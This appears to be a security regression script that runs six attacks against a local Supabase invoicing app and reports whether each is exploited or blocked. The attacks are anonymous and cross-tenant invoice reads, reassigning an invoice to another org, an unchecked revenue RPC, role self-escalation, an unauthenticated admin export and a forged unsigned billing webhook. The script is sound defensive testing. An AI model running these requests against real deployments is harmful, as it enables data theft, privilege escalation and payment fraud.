// Runs real attacks C1..C6 against the LOCAL Supabase stack.
// Usage: node scripts/verify.mjs [--expect vulnerable|hardened] [--mock vulnerable|hardened]
// Last line: SUMMARY state=<branch> exploited=<n>/6 blocked=<n>/6 inconclusive=<n>
import { loadEnv, client, USERS, gitBranch } from './lib.mjs';

const args = process.argv.slice(2);
const opt = (name) => {
  const i = args.indexOf(name);
  return i >= 0 ? args[i + 1] : undefined;
};
const expect = opt('--expect');
const mock = opt('--mock');
for (const [n, v] of [['--expect', expect], ['--mock', mock]]) {
  if (v !== undefined && !['vulnerable', 'hardened'].includes(v)) {
    console.error(`${n} must be vulnerable or hardened`);
    process.exit(2);
  }
}
const stateOf = (mode) => (mode === 'vulnerable' ? 'vulnerable' : 'main');
const IDS = ['C1', 'C2', 'C3', 'C4', 'C5', 'C6'];
const results = [];
const record = (id, verdict, evidence) => results.push({ id, verdict, evidence });

if (mock) {
  console.log('=== MOCK — NOT EVIDENCE === (no request is sent; canned output)');
  for (const id of IDS) {
    record(id, mock === 'vulnerable' ? 'EXPLOITED' : 'BLOCKED', `mock result for ${mock}`);
  }
} else {
  await runReal();
}

async function runReal() {
  const env = loadEnv();
  const { call, signIn } = client(env);
  const sr = (path, o = {}) => call(path, { key: env.SUPABASE_SECRET_KEY, ...o });
  const bobTok = await signIn(USERS.bob);
  const asBob = (path, o = {}) => call(path, { token: bobTok, ...o });

  // Resolve org ids and Bob's invoice through the privileged client.
  const mem = await sr('/rest/v1/org_memberships?select=org_id,role,user_id');
  const users = await sr('/auth/v1/admin/users?per_page=200');
  const uid = (email) => users.json?.users?.find((u) => u.email === email)?.id;
  const orgOf = (email) => mem.json?.find((m) => m.user_id === uid(email))?.org_id;
  const alphaOrg = orgOf(USERS.alice.email);
  const betaOrg = orgOf(USERS.bob.email);
  if (!alphaOrg || !betaOrg) throw new Error('seed data missing. Run: npm run seed');
  const bobInv = (await sr(`/rest/v1/invoices?org_id=eq.${betaOrg}&select=id&limit=1`)).json?.[0]?.id;
  const alphaInv = (await sr(`/rest/v1/invoices?org_id=eq.${alphaOrg}&select=id&limit=1`)).json?.[0]?.id;
  if (!bobInv || !alphaInv) throw new Error('seed invoices missing. Run: npm run seed');
  const invStatus = async (id) => (await sr(`/rest/v1/invoices?id=eq.${id}&select=status,org_id,client_name`)).json?.[0];
  const safe = async (id, fn) => {
    try { await fn(); } catch (e) { record(id, 'INCONCLUSIVE', `error: ${e.message}`); }
  };

  // C1: cross-tenant / anonymous read of invoices.
  await safe('C1', async () => {
    const anon = await call(`/rest/v1/invoices?select=id,org_id`);
    const bob = await asBob(`/rest/v1/invoices?select=id,org_id&org_id=eq.${alphaOrg}`);
    const anonRows = Array.isArray(anon.json) ? anon.json.length : 0;
    const bobRows = Array.isArray(bob.json) ? bob.json.length : 0;
    if (anonRows > 0 || bobRows > 0) {
      record('C1', 'EXPLOITED', `anon read ${anonRows} rows (HTTP ${anon.status}); bob read ${bobRows} org_alpha rows (HTTP ${bob.status})`);
    } else if ([200, 401, 403].includes(anon.status) && [200, 401, 403].includes(bob.status)) {
      record('C1', 'BLOCKED', `anon HTTP ${anon.status} 0 rows; bob HTTP ${bob.status} 0 org_alpha rows`);
    } else {
      record('C1', 'INCONCLUSIVE', `unexpected HTTP anon=${anon.status} bob=${bob.status}`);
    }
  });

  // C2: Bob moves his invoice into org_alpha (missing WITH CHECK).
  await safe('C2', async () => {
    const r = await asBob(`/rest/v1/invoices?id=eq.${bobInv}`, {
      method: 'PATCH', headers: { Prefer: 'return=minimal' }, body: { org_id: alphaOrg },
    });
    const after = await invStatus(bobInv);
    if (after?.org_id === alphaOrg) {
      record('C2', 'EXPLOITED', `bob's invoice moved to org_alpha (HTTP ${r.status})`);
      await sr(`/rest/v1/invoices?id=eq.${bobInv}`, { method: 'PATCH', body: { org_id: betaOrg } });
    } else if (after?.org_id === betaOrg) {
      record('C2', 'BLOCKED', `org_id unchanged (HTTP ${r.status})`);
    } else {
      record('C2', 'INCONCLUSIVE', `could not read invoice after update (HTTP ${r.status})`);
    }
  });

  // C3: get_org_revenue callable without membership check.
  await safe('C3', async () => {
    const anon = await call('/rest/v1/rpc/get_org_revenue', { method: 'POST', body: { target_org_id: alphaOrg } });
    const bob = await asBob('/rest/v1/rpc/get_org_revenue', { method: 'POST', body: { target_org_id: alphaOrg } });
    const ok = (r) => r.status === 200 && r.json !== null && r.json !== undefined && !(Array.isArray(r.json) && r.json.length === 0);
    if (ok(anon) || ok(bob)) {
      record('C3', 'EXPLOITED', `get_org_revenue(org_alpha): anon HTTP ${anon.status}, bob HTTP ${bob.status}, returned data`);
    } else if (anon.status >= 400 || bob.status >= 400 || anon.status === 200) {
      record('C3', 'BLOCKED', `anon HTTP ${anon.status}, bob HTTP ${bob.status}, no data returned`);
    } else {
      record('C3', 'INCONCLUSIVE', `anon HTTP ${anon.status}, bob HTTP ${bob.status}`);
    }
  });

  // C4: privilege escalation via profiles.role and user_metadata.role.
  await safe('C4', async () => {
    const bobId = uid(USERS.bob.email);
    const p = await asBob(`/rest/v1/profiles?id=eq.${bobId}`, {
      method: 'PATCH', headers: { Prefer: 'return=minimal' }, body: { role: 'admin' },
    });
    const prof = (await sr(`/rest/v1/profiles?id=eq.${bobId}&select=role`)).json?.[0]?.role;
    let profileEscalated = prof === 'admin';
    if (profileEscalated) await sr(`/rest/v1/profiles?id=eq.${bobId}`, { method: 'PATCH', body: { role: 'member' } });

    await call('/auth/v1/user', { method: 'PUT', token: bobTok, body: { data: { role: 'admin' } } });
    const elevated = await signIn(USERS.bob);
    const before = await invStatus(alphaInv);
    await call(`/rest/v1/invoices?id=eq.${alphaInv}`, {
      method: 'PATCH', token: elevated, headers: { Prefer: 'return=minimal' }, body: { client_name: 'C4-probe' },
    });
    const after = await invStatus(alphaInv);
    const metaEscalated = after?.client_name === 'C4-probe';
    if (metaEscalated) await sr(`/rest/v1/invoices?id=eq.${alphaInv}`, { method: 'PATCH', body: { client_name: before?.client_name } });
    await sr(`/auth/v1/admin/users/${bobId}`, { method: 'PUT', body: { user_metadata: {} } });

    if (profileEscalated || metaEscalated) {
      record('C4', 'EXPLOITED', `profiles.role self-update persisted=${profileEscalated} (HTTP ${p.status}); user_metadata admin wrote org_alpha invoice=${metaEscalated}`);
    } else {
      record('C4', 'BLOCKED', `profiles.role self-update HTTP ${p.status} not persisted; user_metadata role gave no org_alpha write`);
    }
  });

  // C5: admin-export edge function without a real user.
  await safe('C5', async () => {
    const r = await call('/functions/v1/admin-export', { method: 'POST', body: {} });
    const n = Array.isArray(r.json) ? r.json.length : Array.isArray(r.json?.invoices) ? r.json.invoices.length : 0;
    if (r.status === 200 && n > 0) {
      record('C5', 'EXPLOITED', `publishable key alone: HTTP 200, ${n} invoices`);
    } else if (r.status === 401 || r.status === 403) {
      record('C5', 'BLOCKED', `publishable key alone: HTTP ${r.status}`);
    } else {
      record('C5', 'INCONCLUSIVE', `HTTP ${r.status} ${r.text.slice(0, 80)} (is \`supabase functions serve --env-file .env.local\` running?)`);
    }
  });

  // C6: forged billing webhook.
  await safe('C6', async () => {
    const eventId = `evt_verify_${Date.now()}`;
    const before = await invStatus(bobInv);
    if (before?.status === 'paid') await sr(`/rest/v1/invoices?id=eq.${bobInv}`, { method: 'PATCH', body: { status: 'draft' } });
    const r = await call('/functions/v1/billing-webhook', {
      method: 'POST', body: { id: eventId, type: 'invoice.paid', invoice_id: bobInv },
    });
    const after = await invStatus(bobInv);
    if (after?.status === 'paid') {
      record('C6', 'EXPLOITED', `unsigned POST marked invoice paid (HTTP ${r.status})`);
      await sr(`/rest/v1/invoices?id=eq.${bobInv}`, { method: 'PATCH', body: { status: 'draft' } });
    } else if (r.status >= 400 && r.status < 500 && r.status !== 404) {
      record('C6', 'BLOCKED', `unsigned POST rejected HTTP ${r.status}, invoice still ${after?.status}`);
    } else {
      record('C6', 'INCONCLUSIVE', `HTTP ${r.status} ${r.text.slice(0, 80)}, invoice ${after?.status}`);
    }
    await sr(`/rest/v1/webhook_events?id=eq.${eventId}`, { method: 'DELETE' });
  });
}

const order = Object.fromEntries(IDS.map((id, i) => [id, i]));
results.sort((a, b) => order[a.id] - order[b.id]);
for (const r of results) console.log(`${r.id} ${r.verdict} - ${r.evidence}`);
const count = (v) => results.filter((r) => r.verdict === v).length;
const exploited = count('EXPLOITED');
const blocked = count('BLOCKED');
const inconclusive = IDS.length - exploited - blocked;
const state = mock ? stateOf(mock) : expect ? stateOf(expect) : gitBranch();
if (mock) console.log('=== MOCK — NOT EVIDENCE ===');
console.log(`SUMMARY state=${state} exploited=${exploited}/6 blocked=${blocked}/6 inconclusive=${inconclusive}`);

let code = 0;
if (mock) code = 0;
else if (inconclusive > 0) code = 2;
else if (expect === 'vulnerable' && exploited !== 6) code = 1;
else if (expect === 'hardened' && blocked !== 6) code = 1;
process.exit(code);
